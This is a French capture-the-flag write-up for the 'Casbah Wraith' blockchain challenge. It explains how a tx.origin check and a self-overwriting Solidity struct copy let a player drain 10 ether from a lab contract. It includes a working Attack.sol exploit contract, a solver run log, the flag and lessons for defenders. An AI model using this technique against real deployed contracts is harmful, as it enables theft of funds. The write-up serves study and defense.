# The Casbah Wraith — Blockchain (id 89)

## Énoncé

> Shellmates' event reserve is locked inside an on-chain Casbah archive.  
> Verify the archive's protections and recover the funds.
>
> - [Play](https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/)
>
> **Author:** 0xkryvon

Deux contrats Solidity sont fournis : `CasbahCrypt.sol` et `Setup.sol`. Comme pour le challenge précédent (`The BSides Secret`), le portail web lance une instance Anvil privée par joueur, protégée par un Proof-of-Work, et expose un endpoint `/flag` à appeler une fois le contrat marqué résolu.

Notre objectif est simple à énoncer : **vider les 10 ether (`PRIZE_CHEST`) stockés dans `CasbahCrypt`**. Le contrat `Setup` considère le challenge résolu quand :

```solidity
function isSolved() external view returns (bool) {
    return address(TARGET).balance == 0;
}
```

## 1. Lecture des contrats : deux verrous à ouvrir

### Verrou n°1 — une soumission réservée au joueur... mais pas directement

Dans `CasbahCrypt.sol` :

```solidity
function submitStatement() external {
    require(tx.origin == guest, "origin mismatch");
    require(msg.sender != guest, "invalid submitter");
    require(!_statementClosed, "statement closed");

    _statementAuthor = msg.sender;
}

function closeStatement() external {
    require(tx.origin == guest, "origin mismatch");
    require(msg.sender == _statementAuthor, "unknown statement");
    require(!_statementClosed, "statement closed");

    _statementClosed = true;
}

function enterWing(uint256 wing) external {
    require(_statementClosed, "statement unresolved");
    require(_descentStage == 0, "descent already started");
    require(wing < _crypt.alcoves.length, "unknown wing");
    ...
}
```

Pour pouvoir appeler `enterWing` et `exhume`, il faut d'abord que `_statementClosed` vaille `true`.

`guest` est l'adresse immuable du joueur (`playerAddress`), c'est-à-dire notre wallet EOA. Les contraintes sont :

- `submitStatement` : `tx.origin == guest` **et** `msg.sender != guest` ;
- `closeStatement` : `tx.origin == guest` **et** `msg.sender == _statementAuthor`.

Autrement dit, l'appel doit **partir** de notre wallet (pour que `tx.origin` soit notre adresse), mais **arriver** au contrat via un autre contrat (`msg.sender` différent de notre EOA). C'est le classique piège de `tx.origin` : si le joueur appelle un contrat tiers, ce contrat peut agir sur `CasbahCrypt` avec `tx.origin == guest`.

La solution est donc de déployer un petit contrat `Attack` depuis notre wallet, puis de faire en sorte que notre wallet appelle `Attack`, qui appelle lui-même `CasbahCrypt` :

1. `Attack` appelle `submitStatement()` → `tx.origin = joueur`, `msg.sender = Attack` → `_statementAuthor = Attack` ;
2. `Attack` appelle `closeStatement()` → `msg.sender = Attack == _statementAuthor` → `_statementClosed = true`.

Les deux conditions sont satisfaites dans la même transaction.

### Verrou n°2 — il faut transformer le vrai tombeau en tombeau « vide »

Une fois `_statementClosed` vrai, on peut descendre dans l'arche :

- `enterWing(wing)` copie l'aile choisie dans `_crypt` (la racine) et passe `_descentStage` à 1 ;
- `exhume(alcove)` copie l'alcôve choisie dans `_crypt`, passe `_descentStage` à 2, puis vérifie :

```solidity
require(_crypt.epitaph == _TRUE_EPITAPH, "wrong tomb");
require(_crypt.ward == 0, "the ward still holds");
require(_crypt.seal == bytes32(0), "the seal remains");

(bool success, ) = payable(guest).call{value: address(this).balance}("");
```

Le vrai tombeau est dans l'aile sud (`wing = 1`), alcôve `0`. Son épitaphe est `keccak256("SHELLMATES_BSIDES_ALGIERS_CASBAH")`, mais son `ward` vaut `1` et son `seal` vaut `keccak256(abi.encode(epitaph, 0xB51D35))`, donc non nul. Aucune fonction du contrat ne permet de modifier directement ces champs…

…sauf que `enterWing` et `exhume` font une **copie de struct contenant un tableau dynamique** :

```solidity
_crypt = _crypt.alcoves[wing];   // enterWing
_crypt = _crypt.alcoves[alcove]; // exhume
```

La source de la copie est un élément situé **à l'intérieur** du tableau destination. C'est là que réside la faille : la copie profonde n'est pas atomique, et les écritures dans la destination écrase la source en cours de route.

## 2. Comprendre le stockage et la copie qui écrase la source

### Layout de stockage de `CasbahCrypt`

Les variables se répartissent ainsi (les `immutable` ne prennent pas de slot) :

- **slot 0** : `_statementAuthor` (20 octets) + `_statementClosed` (1 octet) + `_descentStage` (1 octet), tout est packé dans le même slot ;
- **slot 1** : `_crypt.epitaph` ;
- **slot 2** : `_crypt.alcoves.length` ;
- **slot 3** : `_crypt.ward` ;
- **slot 4** : `_crypt.seal`.

Les éléments de `_crypt.alcoves` (les deux ailes) sont stockés à partir de :

```text
B = keccak256(abi.encode(uint256(2)))
```

Chaque `Tomb` fait 4 slots (epitaph, longueur du tableau `alcoves`, ward, seal) :

- aile nord (`wing = 0`) : `B + 0 .. B + 3` ;
- aile sud (`wing = 1`) : `B + 4 .. B + 7`.

L'aile sud a elle-même un tableau `alcoves` dont la longueur est dans le slot `B + 5`, et dont les données (les deux tombeaux) commencent à :

```text
C1 = keccak256(abi.encode(B + 5))
```

- tombeau 0 (le vrai) : `C1 + 0 .. C1 + 3` = `[TRUE_EPITAPH, 0, 1, seal]` ;
- tombeau 1 (faux) : `C1 + 4 .. C1 + 7` = `[FALSE_SOUTH_B, 0, 1, seal]`.

### Ce que fait vraiment `_crypt = _crypt.alcoves[wing]`

Pour une assignation storage → storage d'un struct contenant un tableau dynamique, Solidity effectue une copie profonde, membre par membre. L'ordre observé (et qui explique tout) est :

1. `epitaph` ;
2. le tableau dynamique `alcoves` (redimensionné, puis copié élément par élément — récursivement pour les `Tomb` imbriqués) ;
3. `ward` ;
4. `seal`.

#### `enterWing(1)` — descente dans l'aile sud

On copie l'aile sud (`B + 4`) dans la racine (`slots 1..4`) :

1. `_crypt.epitaph = SOUTH_WING` (lu en `B + 4`).
2. Le tableau `_crypt.alcoves` a déjà une longueur de 2, comme celui de l'aile sud. La base des données reste donc `B`, et la boucle copie les deux feuilles depuis `C1` vers `B` :
   - la feuille 0 (`TRUE`, `ward = 1`, `seal` non nul) est copiée en `B + 0..3` ;
   - la feuille 1 (`FALSE_SOUTH_B`) est copiée en `B + 4..7`… **ce qui écrase le descripteur de l'aile sud lui-même**, puisque celui-ci se trouve justement en `B + 4..7`.
3. Ensuite, pour copier `ward` et `seal` de l'aile source, le compilateur lit `B + 6` et `B + 7`. Mais ces slots viennent d'être écrasés par la copie de la feuille 1 (et le redimensionnement imbriqué a mis ses champs à zéro). La racine récupère donc `ward = 0` et `seal = 0`.

Le point crucial : **après `enterWing(1)`, le vrai tombeau se trouve maintenant dans `_crypt.alcoves[0]`** (`B + 0..3`), avec son épitaphe `TRUE_EPITAPH`, son `ward = 1` et son `seal` d'origine. On l'a bien copié comme élément du tableau racine.

Vérification locale avec un contrat de debug qui expose l'état de `_crypt` :

```text
=== après debugEnter(1)
root.epitaph      = 0x8ea192...  (SOUTH_WING)
root.alcoves.len  = 2
root.ward         = 0
root.seal         = 0
root.alcoves[0].epitaph = 0x80f72c... (TRUE_EPITAPH)
root.alcoves[0].len     = 0
root.alcoves[0].ward    = 1
root.alcoves[0].seal    = 0x84b8f7...
root.alcoves[1].epitaph = FALSE_SOUTH_B
root.alcoves[1].ward    = 0
root.alcoves[1].seal    = 0
```

#### `exhume(0)` — exhumation du vrai tombeau

On copie maintenant `_crypt.alcoves[0]` (le vrai tombeau, situé en `B + 0..3`) dans la racine :

1. `_crypt.epitaph = source.epitaph` → la racine reçoit `TRUE_EPITAPH` (car `B + 0` est encore intact à ce moment).
2. On copie `source.alcoves` (longueur 0) dans `_crypt.alcoves` (longueur 2). Solidity doit donc **réduire** le tableau de 2 à 0. Pour cela, il met la longueur à 0 et **efface les anciens éléments** en mettant à zéro `B + 0 .. B + 7`.
   - Problème : la source de la copie est justement `B + 0..3`. Le nettoyage efface donc `source.ward` (`B + 2`) et `source.seal` (`B + 3`) **avant** qu'ils ne soient copiés !
3. `_crypt.ward = source.ward` → lit `B + 2`, désormais `0`.
4. `_crypt.seal = source.seal` → lit `B + 3`, désormais `0`.

Résultat dans la racine :

```text
_crypt.epitaph = TRUE_EPITAPH
_crypt.ward    = 0
_crypt.seal    = 0
```

Les trois `require` passent, et le contrat envoie tout son solde (`10 ether`) à `guest`, c'est-à-dire à notre wallet. `Setup.isSolved()` renvoie alors `true`.

### Vérification locale des slots

Avec Anvil et Forge, on peut déployer `Setup` avec 10 ether et observer les slots du contrat cible (slots 0 à 4) :

```text
--- initial
slot 0: 0x0000...0000   (auteur bool uint8 à 0)
slot 1: 0x7d713c1f...   (keccak256("THE_CASBAH"))
slot 2: 0x0000...0002   (longueur 2 : les deux ailes)
slot 3: 0x0000...0000
slot 4: 0x0000...0000

--- après enterWing(1)
slot 0: 0x...0101<Attack>   (closed=1, descentStage=1)
slot 1: 0x8ea1921c...       (SOUTH_WING)
slot 2: 0x0000...0002
slot 3: 0x0000...0000
slot 4: 0x0000...0000

--- après exhume(0)
slot 0: 0x...0201<Attack>   (closed=1, descentStage=2)
slot 1: 0x80f72cca...       (TRUE_EPITAPH)
slot 2: 0x0000...0000
slot 3: 0x0000...0000
slot 4: 0x0000...0000
```

Et `isSolved()` passe à `true`, avec `balance = 0`.

## 3. Le contrat d'attaque

Le contrat complet est fourni dans `challenges/blockchain/the-casbah-wraith/exploit/Attack.sol` :

```solidity
interface ICasbahCrypt {
    function submitStatement() external;
    function closeStatement() external;
    function enterWing(uint256 wing) external;
    function exhume(uint256 alcove) external;
}

contract Attack {
    ICasbahCrypt public immutable target;
    address public immutable owner;

    constructor(address target_) {
        target = ICasbahCrypt(target_);
        owner = msg.sender;
    }

    function exploit() external {
        require(msg.sender == owner, "owner");

        // tx.origin == owner (le joueur) mais msg.sender == address(this).
        target.submitStatement();
        target.closeStatement();

        // On descend dans l'aile sud, puis on exhume le vrai tombeau.
        target.enterWing(1);
        target.exhume(0);
    }
}
```

Tout tient dans une seule transaction `exploit()` envoyée depuis le wallet joueur.

## 4. Le portail : PoW, lancement et exécution

Le portail `https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/` fonctionne comme celui de `The BSides Secret` :

- `GET /challenge` renvoie `{"challenge":"s.<d_b64>.<x_b64>"}` ;
- il faut calculer `d` itérations de `x = 1 XOR pow(x, 2^1277, 2^1279 - 1)` (avec `d = 10000`) et renvoyer `s.` + base64 de `x` codé sur 160 octets ;
- `POST /solution` avec `{"solution": "..."}` débloque le lancement ;
- `POST /launch` crée l'instance Anvil et renvoie `RPC_URL`, `PRIVKEY`, `SETUP_CONTRACT_ADDR`, `WALLET_ADDR` ;
- après avoir résolu le contrat, `GET /flag` renvoie le flag.

Le script `challenges/blockchain/the-casbah-wraith/solve.py` automatise tout :

```bash
cd /home/marouane/Downloads/bsidesCTF/challenges/blockchain/the-casbah-wraith
python3 solve.py
```

Extrait de l'exécution réelle :

```text
[1] Récupération du challenge PoW
    challenge : s.AAAnEA==.EgK4u9365n1SSuy8tTebuA==
    PoW résolu en 6.6s
[2] /solution : 200 {"message":"Challenge solved successfully"}
[3] /launch : 200
    RPC    : https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/ee3cbcf8-...?token=...
    SETUP  : 0x106297023816A22EDE286B79755d935C982cc0EC
    WALLET : 0x3b430Ad20352108DE1cBe569C8Cc289B437EdD49
[4] TARGET = 0xbb51164f152F879433fDF22705933327e68056D6
    playerAddress = 0x3b430Ad20352108DE1cBe569C8Cc289B437EdD49
    balance cible avant = 10000000000000000000 wei
[5] Déploiement du contrat Attack depuis le wallet joueur...
    Deployed to: 0x8c4d0C5063025BCAD98b8d756A5DC64a0E489b05
[6] Appel de Attack.exploit() depuis le wallet joueur...
    balance cible après = 0 wei
    isSolved = true
[7] GET /flag ...
    /flag : 200 {"flag":"shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}","message":"Congratulations!","success":true}

FLAG: shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}
```

Après l'attaque, les slots du contrat cible sur l'instance distante confirment l'état attendu :

```text
slot 0: 0x0000000000000000000002018c4d0c5063025bcad98b8d756a5dc64a0e489b05
slot 1: 0x80f72ccaa7c519e69aa470239d21eb0f21479e7241cfdffd45d2642a38fa2925
slot 2: 0x0000000000000000000000000000000000000000000000000000000000000000
slot 3: 0x0000000000000000000000000000000000000000000000000000000000000000
slot 4: 0x0000000000000000000000000000000000000000000000000000000000000000
balance = 0
```

Le slot 0 contient bien l'adresse du contrat `Attack` (`8c4d...9b05`), `_statementClosed = 1`, `_descentStage = 2` ; le slot 1 est `_TRUE_EPITAPH` et les champs `alcoves.length`, `ward`, `seal` sont à zéro.

À noter : le portail renvoie ici le même texte de flag que pour `The BSides Secret` (id 88), probablement parce que l'auteur/infrastructure a réutilisé la même configuration. C'est bien la réponse directe du endpoint `/flag` de **ce** challenge après `isSolved() == true`.

## 5. Flag

```text
shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}
```

## Pourquoi ça marche / leçons

- **`tx.origin` n'est pas une authentification fiable.** Un contrat appelé par le joueur hérite du `tx.origin` du joueur. Ici, `require(tx.origin == guest)` combiné à `require(msg.sender != guest)` est fait pour être contourné par un contrat intermédiaire. Pour identifier l'appelant, on utilise `msg.sender`, jamais `tx.origin`.
- **Une copie de struct storage → storage n'est pas atomique.** `_crypt = _crypt.alcoves[i]` fait une copie profonde membre par membre. Quand la source appartient au tableau de la destination, les redimensionnements et copies intermédiaires modifient la source pendant la copie.
- **Le redimensionnement d'un tableau dynamique efface les anciens éléments.** Dans `exhume(0)`, passer le tableau destination de 2 à 0 met à zéro les anciens slots — c'est-à-dire précisément les `ward` et `seal` de la source — avant leur copie. D'où des champs magiquement à zéro.
- **L'ordre des membres copiés compte.** `epitaph` est copié avant le tableau, donc il garde la bonne valeur (`TRUE_EPITAPH`), tandis que `ward` et `seal` sont lus après le nettoyage et deviennent zéro.
- **`private` ne veut pas dire secret sur une blockchain.** Tout l'état (slots) est lisible via `eth_getStorageAt` / `cast storage`. De même, le commentaire `// [TODO]: replace with the fixed version: 0.8.28` dans le source est trompeur : les métadonnées CBOR du bytecode déployé indiquent `solc 0.8.28`, et le comportement de copie observé reste exploitable. Le code réellement déployé et son comportement font foi, pas les commentaires.
- **Reproduire localement paie.** Déployer les contrats sur Anvil/Forge avec un contrat de debug et dumper les slots permet de comprendre exactement ce que fait la copie, puis de transposer l'exploit sur l'instance distante.

## Fichiers

- `challenges/blockchain/the-casbah-wraith/solve.py` — solveur complet (PoW, launch, déploiement d'`Attack`, exploit, vérification, `/flag`).
- `challenges/blockchain/the-casbah-wraith/exploit/Attack.sol` — contrat d'attaque.
- `challenges/blockchain/the-casbah-wraith/exploit/foundry.toml` — configuration Forge pour compiler/déployer `Attack.sol`.
